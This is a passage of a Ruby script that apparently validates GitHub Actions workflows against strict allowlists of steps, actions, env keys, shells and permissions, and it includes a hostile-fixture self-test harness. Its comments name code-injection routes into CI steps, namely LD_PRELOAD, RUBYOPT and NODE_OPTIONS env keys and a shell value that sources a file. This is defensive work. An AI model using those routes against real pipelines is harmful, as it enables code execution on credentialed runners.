# free value, and it is the job's own.
EXACT_HEAD_START_RUN = <<~'RUN'.strip
  set -euo pipefail
  id="$(gh api --method POST "repos/${REPO}/check-runs" -f name=@CHECK@ -f head_sha="$HEAD_SHA" -f status=in_progress --jq .id)"
  echo "id=$id" >> "$GITHUB_OUTPUT"
RUN
def exact_head_start(check)
  {
    "id" => "head_check",
    "env" => {
      "GH_TOKEN" => "${{ github.token }}",
      "REPO" => "${{ github.repository }}",
      "HEAD_SHA" => "${{ github.event.pull_request.head.sha }}"
    },
    "shell" => "bash",
    "run" => EXACT_HEAD_START_RUN.sub("@CHECK@", check)
  }
end
EXACT_HEAD_FINISH = {
  "if" => "${{ always() && steps.head_check.outputs.id != '' }}",
  "env" => {
    "GH_TOKEN" => "${{ github.token }}",
    "REPO" => "${{ github.repository }}",
    "CHECK_ID" => "${{ steps.head_check.outputs.id }}",
    "JOB_STATUS" => "${{ job.status }}"
  },
  "shell" => "bash",
  "run" => <<~'RUN'.strip
    set -euo pipefail
    case "$JOB_STATUS" in
      success) conclusion=success ;;
      cancelled) conclusion=cancelled ;;
      *) conclusion=failure ;;
    esac
    gh api --method PATCH "repos/${REPO}/check-runs/${CHECK_ID}" -f status=completed -f conclusion="$conclusion" >/dev/null
  RUN
}.freeze

# EXACT ALLOWLISTS for the shape of every job and step, in every workflow this
# policy validates. A job key outside the list (`container:`, `services:`,
# `env:`, `defaults:`, `strategy:`) changes where or how every step runs; a step
# key outside it (`continue-on-error`, `working-directory`, `timeout-minutes`)
# changes what a failure means; a `uses:` other than the pinned entries runs an
# action this policy never read -- `./.github/actions/x` would run from the PR
# checkout -- and a `shell:` other than plain bash (`bash --rcfile ./x.sh -i
# {0}`) sources a file before the run. An env key outside the list (RUBYOPT,
# PATH, LD_PRELOAD, NODE_OPTIONS, ...) loads code into the step's interpreter.
# The lists are the keys these workflows use today and nothing else.
PR_JOB_KEYS = %w[if runs-on timeout-minutes steps].freeze
BUILDER_JOB_KEYS = %w[runs-on timeout-minutes steps].freeze
STEP_KEYS = %w[name id if env shell run uses with].freeze
ADMITTED_USES = [
  "actions/checkout@v7",
  "peter-evans/create-pull-request@22a9089034f40e5a961c8808d113e2c98fb63676"
].freeze
PULL_REQUEST_USES = [READINESS_RENDERED_CHECKOUT].freeze
ADMITTED_STEP_ENV = %w[
  GH_TOKEN REPO HEAD_SHA PR BASE_SHA PR_BODY CHECK_ID JOB_STATUS PINNED_REF NEN_BIN
  NEN STAMP RUN_ID EVENT_HEAD TITLE SUMMARY
].freeze
# `extra_uses` / `extra_env` carry the exceptions selected by the caller for
# the exact workflow form it validates.
def refuse_unadmitted_step_shapes(path, job_name, job, step_maps, job_keys, admitted_uses: ADMITTED_USES, extra_uses: [], extra_env: [])
  extra = job.keys - job_keys
  fail_policy("#{path} job #{job_name} carries #{extra.join(", ")}, which this policy does not admit (#{job_keys.join(", ")} only)") unless extra.empty?
  step_maps.each do |step|
    name = scalar(step["name"]).inspect
    extra = step.keys - STEP_KEYS
    fail_policy("#{path} step #{name} carries #{extra.join(", ")}, which this policy does not admit") unless extra.empty?
    if step.key?("uses")
      uses = scalar(step["uses"])
      fail_policy("#{path} step #{name} uses #{uses.inspect}, which is not an admitted action (#{admitted_uses.join(", ")})") unless (admitted_uses + extra_uses).include?(uses)
      fail_policy("#{path} step #{name} both runs and uses an action") if step.key?("run")
    end
    if step.key?("run")
      fail_policy("#{path} step #{name} must declare shell: bash, exactly") unless scalar(step["shell"]) == "bash"
    elsif step.key?("shell")
      fail_policy("#{path} step #{name} declares a shell with nothing to run")
    end
    next unless step["env"]
    keys = mapping(step["env"], "#{path} step #{name} env").keys
    bad = keys - ADMITTED_STEP_ENV - extra_env
    fail_policy("#{path} step #{name} sets env #{bad.join(", ")}, which is not on the admitted list") unless bad.empty?
  end
end

def sequence(node, context)
  fail_policy("#{context} must be a sequence") unless node.is_a?(Psych::Nodes::Sequence)
  node.children.map(&:value)
end

def reject_write_permissions(node, context)
  return unless node
  mapping(node, context).each do |name, value|
    fail_policy("#{context} grants #{name}: write") if scalar(value) == "write" && name != "checks"
  end
end

def same_repository?(repository, head_repository)
  repository == "zheref/hatsu" && head_repository == repository
end

# --- validate_concurrency PATH ROOT ------------------------------------------
# Shared by both pipelines. `group` is required on every workflow this policy
# knows about — an ungrouped guard or builder can run arbitrarily many copies
# of itself concurrently, which is exactly the race
# `surface-mirror-regenerate.yml`'s own `cancel-in-progress: false` posture is
# there to avoid on the builder side, and burns runner minutes needlessly on
# the guard side. Whether `cancel-in-progress: true` is REQUIRED or FORBIDDEN
# is per-workflow (see CANCEL_IN_PROGRESS_REQUIRED / _FORBIDDEN); `pr-readiness.yml`
# has its own per-PR non-cancelling concurrency policy in
# validate_readiness_concurrency.
def validate_concurrency(path, root, basename: File.basename(path))
  concurrency = mapping(root.fetch("concurrency") { fail_policy("#{path} has no concurrency block") }, "#{path} concurrency")
  fail_policy("#{path} concurrency must declare a group") unless concurrency.key?("group")
  extra = concurrency.keys - %w[group cancel-in-progress]
  fail_policy("#{path} concurrency has unexpected keys #{extra.inspect}") unless extra.empty?
  cancel = concurrency.key?("cancel-in-progress") ? scalar(concurrency["cancel-in-progress"]) : nil
  if CANCEL_IN_PROGRESS_REQUIRED.include?(basename)
    fail_policy("#{path} concurrency must set cancel-in-progress: true") unless cancel == "true"
  elsif CANCEL_IN_PROGRESS_FORBIDDEN.include?(basename)
    fail_policy("#{path} concurrency must not set cancel-in-progress: true — it is a builder, not a PR guard, and cancelling it mid-run risks a half-written surfaces/ tree") if cancel == "true"
  end
end

# --- validate_readiness_concurrency PATH ROOT REQUIRE_NON_CANCELLING: ---------
# pr-readiness.yml runs a PR check whose `review_requested` event frequently
# follows `opened` on the same head commit (zheref/hatsu#594). Cancelling
# in-progress runs drops the `opened` check run into `cancelled`; setting
# `cancel-in-progress: false` on a per-PR group preserves the active evaluation
# when review events arrive instead of cancelling it.
#
# During Step 1 of zheref/hatsu#594, legacy `cancel-in-progress: true` and
# non-cancelling `cancel-in-progress: false` are both admitted unless
# `require_non_cancelling: true`; the per-PR group and absence of job-level
# `concurrency` overrides are always enforced, and unexpected concurrency keys
# such as `queue:` are always rejected (GitHub Actions only admits `group` and
# `cancel-in-progress`).
def validate_readiness_concurrency(path, root, require_non_cancelling: false)
  concurrency = mapping(root.fetch("concurrency") { fail_policy("#{path} has no concurrency block") }, "#{path} concurrency")
  group = scalar(concurrency.fetch("group") { fail_policy("#{path} concurrency must declare a group") })
  extra = concurrency.keys - %w[group cancel-in-progress]
  fail_policy("#{path} concurrency has unexpected keys #{extra.inspect}") unless extra.empty?
  unless group == READINESS_CONCURRENCY_GROUP
    fail_policy("#{path} readiness concurrency group must be #{READINESS_CONCURRENCY_GROUP.inspect} (per-PR isolation; got #{group.inspect})")
  end
  if root["jobs"]
    jobs = mapping(root["jobs"], "#{path} jobs")
    jobs.each do |job_name, job_node|
      job = mapping(job_node, "#{path} job #{job_name}")
      if job.key?("concurrency")
        fail_policy("#{path} job #{job_name} must not override workflow readiness concurrency")
      end
    end
  end
  cancel = concurrency.key?("cancel-in-progress") ? scalar(concurrency["cancel-in-progress"]) : nil
  if require_non_cancelling
    unless cancel == "false"
      fail_policy("#{path} readiness concurrency must set cancel-in-progress: false (zheref/hatsu#594)")
    end
  elsif !%w[true false].include?(cancel)
    fail_policy("#{path} readiness concurrency cancel-in-progress must be true or false (got #{cancel.inspect})")
  end
end

# --- validate_timeout PATH JOB_NAME JOB -------------------------------------
# `timeout-minutes` is required on EVERY job this policy validates, PR-target
# or builder alike: an unbounded job is an unbounded credentialed runner
# minute, and the value itself is left to the workflow's own judgement (a
# guard's few minutes vs. a builder's regeneration) rather than fixed here.
def validate_timeout(path, job_name, job)
  timeout = job["timeout-minutes"]
  fail_policy("#{path} job #{job_name} needs timeout-minutes") unless timeout
  fail_policy("#{path} job #{job_name} timeout-minutes must be a positive integer") unless scalar(timeout) =~ /\A[1-9][0-9]*\z/
end

# `reason`, when given, must match the refusal fail_policy printed: a case
# that names a property asserts the refusal for that property, never merely a
# refusal (Feitan, hanten on #136).
def expect_rejected(label, reason = nil)
  captured = StringIO.new
  real_stderr = $stderr
  rejected = false
  begin
    $stderr = captured
    yield
  rescue SystemExit => error
    raise unless error.status == 1
    rejected = true
  ensure
    $stderr = real_stderr
    $stderr.write(captured.string)
  end
  fail_policy("#{label} was accepted") unless rejected
  return if reason.nil? || captured.string.match?(reason)
  fail_policy("#{label} was refused for another reason: #{captured.string.strip}")
end

# --- A HOSTILE FIXTURE CHANGES WHAT RUNS, OR STOPS AS BROKEN (zheref/hatsu#136)
# Most hostile fixtures edit a REAL workflow at a literal, and `String#sub`
# takes the FIRST occurrence -- which a comment can hold. On #134 a comment
# above surface-mirror-check.yml's pin step spelled the trusted contract path,
# the edit landed in the comment, the read it attacks was left as it was, and
# the case went red. That was the loud form. The quiet one is an edit
# redirected somewhere that still leaves the guard something to reject: the
# suite stays green while the case no longer tests what it names.
#
# So no occurrence is taken on trust. `fixture_sub` tries each in order and
# keeps the first whose edit changes what the parser and the shell see (YAML
# comments are not in the parse; fixture_code drops a run's comment text) --
# inside the one step the fixture names, and nowhere else, or outside every
# step when it names none. When no occurrence qualifies, the self-test stops
# as a BROKEN FIXTURE naming the case. Prose in a workflow may therefore spell
# any literal a fixture edits.

# A run as bash reads it, for the fixtures' comparisons only, never a verdict:
# each comment's text is dropped and its `#` kept, so a comment can neither
# hold a fixture's edit nor hide that one was added. A `#` opens a comment
# where bash's does -- at the start of a word, outside '...', "..." and
# ANSI-C $'...' quotes, escapes and `${...}`, with `$(...)` nesting tracked --
# and a heredoc's body is passed over as data, up to its delimiter line.
#
# It is a reader, not a parser, and it can still misread in two directions.
# Code read as a comment hides an edit, which stops the self-test as a broken
# fixture. A comment read as code can hold a fixture's edit again, and the
# case then fails as accepted or, if the guard refuses the edited comment
# too, passes having tested nothing. The causes known to do that are a `<<`
# shift inside `$(( ))`, taken for a heredoc; a `case` pattern's `)` inside a
# `$( )`, taken as its close; a heredoc delimiter that is quoted in part or
# begins with a digit; and backquotes, which are not tracked. No workflow
# here uses any of them (Nobunaga, hanten on #136).
def fixture_code(run)
  out = +""
  stack = [:code]
  heredocs = []
  prev = "\n"
  i = 0
  while i < run.length
    ch = run[i]
    state = stack.last
    if ch == "\n" && state == :code && !heredocs.empty?
      out << ch
      i += 1
      heredocs.each do |word, tabs|
        while i < run.length
          eol = run.index("\n", i) || run.length
          line = run[i...eol]
          out << run[i...[eol + 1, run.length].min]
          i = eol + 1
          break if (tabs ? line.sub(/\A\t+/, "") : line) == word
        end
      end
      heredocs.clear
      prev = "\n"
      next
    end
    heredoc = state == :code && run[i, 2] == "<<" && run[i + 2] != "<" &&
              run[i..-1].match(/\A<<(-?)[ \t]*(?:'([^'\n]*)'|"([^"\n]*)"|\\?([A-Za-z_][A-Za-z0-9_]*))/)
    opener = ch == "$" && { dq: %w[( {], code: %w[{ '], brace: %w[{ '] }.fetch(state, []).include?(run[i + 1])
    if state == :sq
      stack.pop if ch == "'"
    elsif ch == "\\" && i + 1 < run.length
      out << ch << run[i + 1]
      prev = run[i + 1]
      i += 2
      next
    elsif heredoc
      heredocs << [heredoc[2] || heredoc[3] || heredoc[4], heredoc[1] == "-"]
      out << heredoc[0]
      prev = heredoc[0][-1]
      i += heredoc[0].length
      next
    elsif opener
      stack.push({ "(" => :code, "{" => :brace, "'" => :ansi }.fetch(run[i + 1]))
      out << ch << run[i + 1]
      prev = run[i + 1]
      i += 2
      next
    elsif state == :ansi
      stack.pop if ch == "'"
    elsif state == :dq
      stack.pop if ch == '"'
    elsif ch == "#" && state == :code && prev.match?(/[\s;&|()<>]/)
      out << ch
      i += 1 while i < run.length && run[i] != "\n"
      prev = ch
      next
    elsif ch == "'" || ch == '"'
      stack.push(ch == "'" ? :sq : :dq)
    elsif ch == "("
      stack.push(:code)
    elsif (ch == ")" && state == :code && stack.length > 1) || (ch == "}" && state == :brace)
      stack.pop
    end
    out << ch
    prev = ch
    i += 1
  end
  out
end

# What the parser and the shell see of a workflow, comments gone: the node tree,
# quoting ignored, every `run` through fixture_code. `mask`, one step mapping,
# is left out of its sequence, so the rest can be compared without it.
def fixture_view(node, mask = nil, key = nil)
  case node
  when Psych::Nodes::Document then fixture_view(node.root, mask)
  when Psych::Nodes::Mapping
    [:map, node.anchor, node.tag, node.children.each_slice(2).map { |name, value|
      [fixture_view(name, mask), fixture_view(value, mask, name.is_a?(Psych::Nodes::Scalar) ? name.value : nil)]
    }]
  when Psych::Nodes::Sequence
    [:seq, node.anchor, node.tag, node.children.reject { |child| child.equal?(mask) }.map { |child| fixture_view(child, mask) }]
  when Psych::Nodes::Scalar then [:scalar, node.anchor, node.tag, key == "run" ? fixture_code(node.value) : node.value]
  when Psych::Nodes::Alias then [:alias, node.anchor]
  else [node.class.name]
  end
end

def fixture_key(node, key)
  return nil unless node.is_a?(Psych::Nodes::Mapping)
  pair = node.children.each_slice(2).find { |name, _| name.is_a?(Psych::Nodes::Scalar) && name.value == key }
  pair && pair.last
end

# Every step mapping under jobs.*.steps, as [name, node], in order.
def fixture_steps(document)
  jobs = fixture_key(document.root, "jobs")
  return [] unless jobs.is_a?(Psych::Nodes::Mapping)
  jobs.children.each_slice(2).flat_map do |_, job|
    steps = fixture_key(job, "steps")
    next [] unless steps.is_a?(Psych::Nodes::Sequence)
    steps.children.map do |step|
      name = fixture_key(step, "name")
      [name.is_a?(Psych::Nodes::Scalar) ? name.value : nil, step]
    end
  end
end

# Each place `from` (a String, or a Regexp whose `to` may be a lambda over the
# match) occurs in `text`, as [start, finish, replacement], in order.
def fixture_occurrences(text, from, to)
  found = []
  if from.is_a?(Regexp)
    text.scan(from) { match = Regexp.last_match; found << [match.begin(0), match.end(0), to.respond_to?(:call) ? to.call(match) : to] }
  else
    at = 0
    while (index = text.index(from, at))
      found << [index, index + from.length, to]
      at = index + 1
    end
  end
  found
end

# `base` with the first occurrence of `from` that changes the step named
# `step` -- adds, edits, moves or removes it -- and nothing else; or, with no
# step named, something outside every step and no step at all.
def fixture_sub(label, base, from, to, step: nil)
  before = Psych.parse(base)
  before_steps = fixture_steps(before)
  before_step = step && before_steps.find { |name, _| name == step }&.last
  before_view = fixture_view(before, before_step)
  fixture_occurrences(base, from, to).each do |start, finish, replacement|
    text = base[0...start] + replacement + base[finish..-1]
    after = begin
      Psych.parse(text)
    rescue Psych::SyntaxError
      next
    end
    after_steps = fixture_steps(after)
    if step
      after_step = after_steps.find { |name, _| name == step }&.last
      next if after_step.nil? && before_step.nil?
      if before_step && after_step && fixture_view(after_step) == fixture_view(before_step)
        # The same step, unedited: still a change if it MOVED.
        next if after_steps.index { |pair| pair.last.equal?(after_step) } == before_steps.index { |pair| pair.last.equal?(before_step) }
      end
      next unless fixture_view(after, after_step) == before_view
    else
      next unless after_steps.map { |_, node| fixture_view(node) } == before_steps.map { |_, node| fixture_view(node) }
      next if fixture_view(after) == before_view
    end
    return text
  end
  where = step ? "step #{step.inspect} and only it" : "the workflow outside its steps"
  fail_policy("self-test: BROKEN FIXTURE #{label.inspect}: no occurrence of #{from.inspect} outside a comment " \
              "changes #{where}, so the case would test nothing")
end

# A fixture built whole rather than by fixture_sub must still change what runs.
def fixture_changed!(label, base, text)
  return unless fixture_view(Psych.parse(text)) == fixture_view(Psych.parse(base))
  fail_policy("self-test: BROKEN FIXTURE #{label.inspect}: it changes nothing but comments, so the case would test nothing")
end

# `hatsu`: the root holds templates/pr-readiness.yml, the source of tenkai's
# rendered readiness form, so it is Hatsu's own repository.
def validate_workflow(path, hatsu: false, require_non_cancelling_readiness: false)
  document = Psych.parse_file(path)
  fail_policy("#{path} is empty or carries no YAML document") unless document && document.root
  reject_duplicate_keys(document.root, path)
  root = mapping(document.root, path)
  triggers = mapping(root.fetch("on") { fail_policy("#{path} has no on mapping") }, "#{path} on")
  basename = File.basename(path)
  basename = PORTABLE_HOSTED_ALIASES.fetch(basename, basename)
  expected_shapes = ALLOWED_TYPE_SHAPES.fetch(basename) { fail_policy("#{path} has no declared trigger policy") }
  ordinary_pr = triggers.key?("pull_request")
  if ordinary_pr
    expected_shapes = expected_shapes.map do |shape|
      shape.transform_keys { |event| event == "pull_request_target" ? "pull_request" : event }
    end
  end
  expected_events = expected_shapes.first.keys
  triggers.keys.each do |event|
    fail_policy("#{path} uses trigger #{event.inspect}, which is not an admitted privileged trigger") unless ALLOWED_TRIGGERS.include?(event)
  end
  fail_policy("#{path} trigger set changed") unless triggers.keys.sort == expected_events.sort
  expected_events.each do |event|
    trigger = mapping(triggers[event], "#{path} #{event}")
    trigger_types = sequence(trigger.fetch("types") { fail_policy("#{path} #{event} has no types") }, "#{path} #{event} types")
    allowed_types = expected_shapes.map { |shape| shape.fetch(event) }.uniq
    fail_policy("#{path} #{event} types changed") unless allowed_types.include?(trigger_types)
    # `paths:` is a declared, per-(workflow, event) EXTRA key — absent here
    # means FORBIDDEN, not merely unchecked. plugin-bump-check.yml and
    # pr-readiness.yml must judge every pull request, so they carry no filter;
    # surface-mirror-check.yml's own job only reads the surface-relevant tree,
    # so it may.
    expected_paths = EXPECTED_PATHS.dig(basename, event)
    allowed_keys = expected_paths ? %w[paths types] : %w[types]
    fail_policy("#{path} #{event} has unexpected keys") unless trigger.keys.sort == allowed_keys
    next unless expected_paths
    actual_paths = sequence(trigger.fetch("paths") { fail_policy("#{path} #{event} has no paths") }, "#{path} #{event} paths")
    fail_policy("#{path} #{event} paths changed") unless actual_paths == expected_paths
  end
  targets_pr = true
  reject_write_permissions(root["permissions"], "#{path} permissions")
  if targets_pr && scalar(mapping(root["permissions"], "#{path} permissions")["checks"]) != "write"
    fail_policy("#{path} needs only checks: write to publish the exact-head result")
  end
  if ordinary_pr
    expected_permissions = { "checks" => "write", "contents" => "read" }
    PULL_REQUEST_READ_PERMISSIONS.fetch(basename, []).each { |name| expected_permissions[name] = "read" }
    permissions = mapping(root["permissions"], "#{path} permissions").transform_values { |node| scalar(node) }
    fail_policy("#{path} pull_request permissions must match the declared permissions") unless permissions == expected_permissions
  end
  validate_concurrency(path, root, basename: basename) unless basename == "pr-readiness.yml"

  jobs = mapping(root.fetch("jobs") { fail_policy("#{path} has no jobs mapping") }, "#{path} jobs")
  expected_job = EXPECTED_JOBS.fetch(basename) { fail_policy("#{path} has no declared job policy") }
  fail_policy("#{path} job id must be exactly #{expected_job}") unless jobs.keys == [expected_job]
  jobs.each do |job_name, job_node|
    job = mapping(job_node, "#{path} job #{job_name}")
    allowed_guards = ALLOWED_JOB_GUARDS.fetch(basename) { fail_policy("#{path} has no declared job guard") }
    if targets_pr && !allowed_guards.include?(scalar(job["if"]))
      shapes = allowed_guards.length > 1 ? "bare or with the draft-skip conjunction" : "with the draft-skip conjunction"
      fail_policy("#{path} job #{job_name} needs the same-repository job guard, #{shapes}")
    end

    validate_timeout(path, job_name, job)

    runner_node = job.fetch("runs-on") { fail_policy("#{path} job #{job_name} has no runs-on") }
    runner = runner_node.is_a?(Psych::Nodes::Sequence) ? sequence(runner_node, "runs-on") : scalar(runner_node)
    allowed = approved_runner?(runner)
    fail_policy("#{path} job #{job_name} uses an unapproved runner #{runner.inspect}") unless allowed
    if (PORTABLE_HOSTED_WORKFLOWS + PENDING_HOSTED_WORKFLOWS).include?(basename) && runner != HOSTED_RUNNER
      fail_policy("#{path} is portable and must use GitHub-hosted ubuntu-latest")
    end

    fail_policy("#{path} job #{job_name} must inherit workflow permissions") if job.key?("permissions")

    next unless targets_pr
    steps_node = job.fetch("steps") { fail_policy("#{path} job #{job_name} has no steps") }
    fail_policy("#{path} job #{job_name} steps must be a sequence") unless steps_node.is_a?(Psych::Nodes::Sequence)
    steps = steps_node.children
    step_maps = steps.each_with_index.map { |node, index| mapping(node, "#{path} job #{job_name} step #{index + 1}") }
    step_names = step_maps.map { |step| scalar(step["name"]) }
    fail_policy("#{path} job #{job_name} step set or order changed") unless ALLOWED_STEP_SHAPES.fetch(basename).include?(step_names)
    pr_checkouts = ordinary_pr ? PULL_REQUEST_CHECKOUT_STEPS : {}
    pr_checkouts.each do |name, frozen|
      if name == PULL_REQUEST_CHECKOUT_STEPS.keys.first && step_names.include?(TRAILER_GUARD_STEP)
        frozen = frozen.merge("with" => frozen.fetch("with").merge("fetch-depth" => "0"))
      end
      require_frozen_step(step_maps.find { |step| scalar(step["name"]) == name }, frozen, "#{path} #{name.inspect}")
    end
    # The readiness shape carries no freshness step: its guarantee is in the
    # verdict step, and EVERY step of the job is admitted only in its exact
    # frozen form (READINESS_FROZEN_STEPS), so no earlier step can reach the
    # verdict through the environment, the PATH, a shell or an action.
    extra_uses = []
    extra_env = []
    rendered = false
    integrity_rendered = false
    # The nen digest step (zheref/hatsu#230) and the bootstrap beside it.
    digest_name, digest_frozen = NEN_DIGEST_STEPS[basename]
    carries_digest = digest_name && step_names.include?(digest_name)
    bootstrap_step = step_maps.find { |step| scalar(step["name"]).to_s.start_with?("Bootstrap nen at ") }
    if basename == "pr-readiness.yml"
      # The legacy event distinguishes forms by checkout pin. The ordinary PR
      # forms share the pin, so use Tenkai's policy-step environment there.
      head_step = step_maps.find { |step| scalar(step["name"]) == READINESS_FROZEN_STEPS.keys.first }
      rendered = if ordinary_pr
                   policy = step_maps.find { |step| scalar(step["name"]) == "Enforce workflow runner policy from trusted workflow revision" }
                   policy["env"] && mapping(policy["env"], "#{path} policy env").key?("TENKAI_GUARD_REQUIRED")
                 else
                   head_step && scalar(head_step["uses"]) == READINESS_RENDERED_CHECKOUT
                 end
      validate_readiness_concurrency(path, root, require_non_cancelling: require_non_cancelling_readiness)
      # Tenkai's rendering carries no digest step, and Hatsu's own repository
      # carries only its own form, so no pull request there can trade the
      # checked bootstrap for the consumer's (Feitan, hanten on #230).
      if rendered && carries_digest
        fail_policy("#{path} tenkai's rendered readiness form carries no #{digest_name.inspect} step")
      end
      if rendered && hatsu
        fail_policy("#{path} is tenkai's rendered readiness form; Hatsu's own repository, which holds templates/pr-readiness.yml, carries only its own form")
      end
    end
    # Nothing runs the binary before the digest step has checked it: beside
    # that step, a bootstrap that still prints `--version` is the old order.
    if carries_digest && bootstrap_step && scalar(bootstrap_step["run"]).to_s.include?("--version")
      fail_policy("#{path} step #{scalar(bootstrap_step["name"]).inspect} runs the bootstrapped nen (--version) before #{digest_name.inspect} has checked it")
    end
    if basename == "pr-readiness.yml"
      if rendered
        pin_step = step_maps.find { |step| scalar(step["name"]) == "Read the pinned nen ref from trusted nen/contract.json" }
        pin_env = pin_step && pin_step["env"] ? mapping(pin_step["env"], "#{path} rendered pin env") : {}
        integrity_rendered = pin_env.key?("TENKAI_FALLBACK_SCRIPT_SHA256")
      end
      form = rendered ? (integrity_rendered ? READINESS_INTEGRITY_STEPS : READINESS_RENDERED_STEPS) : READINESS_FROZEN_STEPS
      form = form.merge(scalar(bootstrap_step["name"]) => NEN_BOOTSTRAP_NEXT) if carries_digest && bootstrap_step
      kind = rendered ? "rendered" : "frozen"
      form.each do |name, frozen|
        next if pr_checkouts.key?(name)
        frozen = digest_frozen if name == digest_name # the digest step's form (NEN_DIGEST_STEPS)
        require_frozen_step(step_maps.find { |step| scalar(step["name"]) == name }, frozen, "#{path} #{kind} readiness step #{name.inspect}")
      end
      if rendered
        guard = scalar(mapping(step_maps[2]["env"], "#{path} policy env")["TENKAI_GUARD_REQUIRED"])
        fallback = scalar(mapping(step_maps[3]["env"], "#{path} pin env")["TENKAI_PIN_FALLBACK_ALLOWED"])
        unless TENKAI_RENDERED_PAIRS.include?([guard, fallback])
          fail_policy("#{path} rendered readiness pairs TENKAI_GUARD_REQUIRED=#{guard} with TENKAI_PIN_FALLBACK_ALLOWED=#{fallback}, which tenkai never renders")
        end
        extra_uses = READINESS_RENDERED_USES
        extra_env = integrity_rendered ? READINESS_INTEGRITY_ENV : READINESS_RENDERED_ENV
      end
    end
    if basename == "surface-mirror-check.yml"
      require_frozen_step(step_maps.find { |step| scalar(step["name"]) == DRIFT_STEP }, [DRIFT_FROZEN_GUARD, DRIFT_FROZEN_GUARD_NEXT], "#{path} #{DRIFT_STEP.inspect}")
    end
    if basename == PROSE_WORKFLOW
      require_frozen_step(step_maps.find { |step| scalar(step["name"]) == PROSE_GUARD_STEP }, PROSE_FROZEN_GUARD,
                          "#{path} #{PROSE_GUARD_STEP.inspect}")
    end
    if basename == CANON_LINT_WORKFLOW
      if step_names == CANON_LINT_NEN_STEPS
        extra_env = ["SCRIPT_SHA256"]
        CANON_LINT_NEN_FROZEN_STEPS.each do |name, frozen|
          next if pr_checkouts.key?(name)
          require_frozen_step(step_maps.find { |step| scalar(step["name"]) == name }, frozen,
                              "#{path} #{name.inspect}")
        end
      else
        require_frozen_step(step_maps.find { |step| scalar(step["name"]) == CANON_LINT_STEP }, CANON_LINT_FROZEN_GUARD,
                            "#{path} #{CANON_LINT_STEP.inspect}")
        require_frozen_step(step_maps.find { |step| scalar(step["name"]) == CANON_LINT_NODE_STEP }, CANON_LINT_FROZEN_NODE,
                            "#{path} #{CANON_LINT_NODE_STEP.inspect}")
        extra_uses = [CANON_LINT_NODE_USES]
      end
    end
    if basename == "plugin-bump-check.yml"
      node_step = step_maps.find { |step| scalar(step["name"]) == PLUGIN_BUMP_NODE_STEP }
      step_maps.each do |step|
        if scalar(step["uses"]) == CANON_LINT_NODE_USES && scalar(step["name"]) != PLUGIN_BUMP_NODE_STEP
          fail_policy("#{path} setup-node is admitted only at #{PLUGIN_BUMP_NODE_STEP.inspect}")
        end
      end
      typed_api = step_maps.any? { |step| code_of(scalar(step["run"])).include?(".trusted/scripts/plugin_bump_api_retry.mts") }
      fail_policy("#{path} typed plugin bump API reader requires its pinned Node runtime step") if typed_api && !node_step
      if node_step
        require_frozen_step(node_step, PLUGIN_BUMP_NODE_FROZEN, "#{path} #{PLUGIN_BUMP_NODE_STEP.inspect}")
        extra_uses = [CANON_LINT_NODE_USES]
      end
    end
    if basename == "plugin-bump-check.yml" && step_names.include?(TRAILER_GUARD_STEP)
      trailer_step = step_maps.find { |step| scalar(step["name"]) == TRAILER_GUARD_STEP }
      require_frozen_step(trailer_step, TRAILER_FROZEN_GUARD, "#{path} #{TRAILER_GUARD_STEP.inspect}")
      head_step = step_maps.find { |step| scalar(step["name"]) == "Checkout PR head (data only — nothing from here is executed)" }
      fetch_depth = scalar(mapping(head_step["with"], "#{path} head checkout with")["fetch-depth"])
      fail_policy("#{path} forbidden trailer guard needs full PR head history") unless fetch_depth == "0"
    end
    # The canon-contracts step in its one admitted form wherever
    # surface-mirror-check.yml carries it (zheref/hatsu#223, both steps landed).
    if basename == "surface-mirror-check.yml" && step_names.include?(CANON_CONTRACTS_STEP)
      require_frozen_step(step_maps.find { |step| scalar(step["name"]) == CANON_CONTRACTS_STEP }, CANON_CONTRACTS_FROZEN,
                          "#{path} #{CANON_CONTRACTS_STEP.inspect}")
    end
    if basename == "surface-mirror-check.yml" && step_names.include?(DIRECT_MATRIX_STEP)
      require_frozen_step(step_maps.find { |step| scalar(step["name"]) == DIRECT_MATRIX_STEP }, DIRECT_MATRIX_FROZEN,
                          "#{path} #{DIRECT_MATRIX_STEP.inspect}")
    end
    if basename == "surface-mirror-check.yml" && step_names.include?(REDACTION_FIXTURE_STEP)
      require_frozen_step(step_maps.find { |step| scalar(step["name"]) == REDACTION_FIXTURE_STEP }, REDACTION_FIXTURE_FROZEN,
                          "#{path} #{REDACTION_FIXTURE_STEP.inspect}")
    end
    # The digest step in its one admitted form wherever a workflow carries it,
    # and the bootstrap beside it in the form the digest step selects.
    if carries_digest
      require_frozen_step(step_maps.find { |step| scalar(step["name"]) == digest_name }, digest_frozen, "#{path} #{digest_name.inspect}")
    end
    if digest_name && bootstrap_step
      bootstrap_form = if basename == CANON_LINT_WORKFLOW
                         CANON_LINT_NEN_BOOTSTRAP
                       elsif carries_digest
                         NEN_BOOTSTRAP_NEXT
                       else
                         integrity_rendered ? READINESS_INTEGRITY_BOOTSTRAP : READINESS_FROZEN_BOOTSTRAP
                       end
      require_frozen_step(bootstrap_step, bootstrap_form, "#{path} #{scalar(bootstrap_step["name"]).inspect}")
    end
    admitted_uses = ordinary_pr ? PULL_REQUEST_USES : ADMITTED_USES
    refuse_unadmitted_step_shapes(path, job_name, job, step_maps, PR_JOB_KEYS, admitted_uses: admitted_uses,
                                  extra_uses: extra_uses, extra_env: extra_env)
    starter = step_maps.first
    finisher = step_maps.last
    expected_check_name = basename == "plugin-bump-check.yml" ? "check" : job_name
    exact_name = /(?:^|\s)-f name=#{Regexp.escape(expected_check_name)}(?:\s|$)/
    creation = CHECK_CREATION.fetch(basename) { fail_policy("#{path} has no declared check-creation policy") }
    if creation == :start
      start_env = mapping(starter["env"], "#{path} exact-head check env")
      unless scalar(starter["id"]) == "head_check" && scalar(start_env["HEAD_SHA"]) == "${{ github.event.pull_request.head.sha }}" && scalar(starter["run"])&.match?(exact_name)
        fail_policy("#{path} job #{job_name} must create #{expected_check_name} on the exact event head before other work")
      end
      require_frozen_step(starter, exact_head_start(expected_check_name), "#{path} #{scalar(starter["name"]).inspect}")
    else
      # :end -- nothing may create the check before the work, and the FINAL step
      # must create it already completed against the exact event head.
      # ANY check-run creation, not just this name. nen treats a non-empty
      # all-green rollup as satisfying CON-32(a), so a check created early under
      # ANOTHER name -- or through a variable -- certifies the workflow just as
      # effectively as one named `readiness`.
      if step_maps[0...-1].any? { |step| code_of(scalar(step["run"])).include?("check-runs") }
        fail_policy("#{path} job #{job_name} declares :end check creation but touches check-runs before the final step")
      end
      finish_env = mapping(finisher["env"], "#{path} exact-head check env")
      finish_run = code_of(scalar(finisher["run"]))
      # The env var having the right VALUE proves nothing about the POST unless
